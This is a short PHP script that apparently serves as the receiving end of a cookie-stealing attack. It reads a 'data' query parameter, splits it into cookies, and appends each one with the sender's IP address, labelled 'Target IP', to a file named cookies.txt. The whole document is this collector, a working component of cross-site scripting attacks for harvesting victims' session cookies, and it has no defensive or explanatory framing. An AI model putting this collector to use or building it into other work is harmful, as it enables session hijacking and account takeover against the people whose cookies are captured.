<?php
if (isset($_GET['data'])) {
    $list = explode(";", $_GET['data']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Target IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
